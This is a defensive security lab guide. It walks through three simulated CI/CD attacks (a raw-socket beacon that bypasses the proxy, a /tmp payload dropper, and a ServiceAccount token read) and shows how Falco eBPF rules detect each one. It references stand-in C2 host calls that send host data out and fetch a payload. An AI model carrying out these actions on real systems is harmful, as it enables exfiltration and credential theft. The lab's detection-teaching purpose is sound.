# Lab 03 — Proxy Bypass & Kernel eBPF Detection

**Goal:** Understand why an HTTP proxy alone is insufficient for CI/CD security, and watch Falco's eBPF syscall sensor catch **raw socket C2 beacons**, **`/tmp` dropper binaries**, and **Kubernetes API recon**.

---

## Scenario 1: Reverse Shell / Proxy Bypass (`attack-reverse-shell`)

Click **Clear Telemetry** in `http://localhost:8180`, then run:

```bash
make run-job JOB=attack-reverse-shell
```

What `services/runners/attack-reverse-shell.sh` does:
- Ignores `HTTP_PROXY` completely and uses Python `socket.create_connection(("attacker-c2.ci-system.svc.cluster.local", 4444))`.
- Sends a beacon containing `id` and hostname, and holds the socket open for 12 seconds.

**Observe:**
- **Egress Proxy Audit Log:** **0 new requests!** Even if `egress-proxy` is in `IPS (Block)` mode, it cannot see raw TCP sockets that never talk to port `3128`.
- **Falco Alert:** Fires `CI Direct Outbound Proxy Bypass` (`CRITICAL`) showing the exact destination IP, port `4444`, process `python3`, and pod name.
- *(See Lab 05 for how a Kubernetes `NetworkPolicy` closes this L3/L4 bypass at the network layer.)*

---

## Scenario 2: Staged Malware Dropper (`attack-dropper-exec`)

Click **Clear Telemetry**, ensure Egress Proxy is in `IDS (Detect)` mode, and run:

```bash
make run-job JOB=attack-dropper-exec
```

**Observe:**
- Egress Proxy logs `GET http://attacker-c2.ci-system.svc.cluster.local:9000/payload.sh`.
- Falco fires `CI Execution from Temp Directory` (`CRITICAL`) on `execve` because `/tmp/stage-helper` has `proc.exepath` starting with `/tmp/`.

---

## Scenario 3: Kubernetes ServiceAccount Recon (`attack-k8s-recon`)

Click **Clear Telemetry**, then run:

```bash
make run-job JOB=attack-k8s-recon
```

**Observe:**
- By default, Kubernetes mounts a ServiceAccount token at `/var/run/secrets/kubernetes.io/serviceaccount/token` inside every pod.
- Falco fires **both**:
  1. `CI Kubernetes ServiceAccount Token Read` (`openat` on the SA token path)
  2. `CI Direct Outbound Proxy Bypass` (`connect` to Kubernetes API `:443` or internal cluster IP, bypassing `:3128`)

**Next:** [Lab 04 — Falco Rule Engineering & Tuning](04-rule-engineering-and-tuning.md)
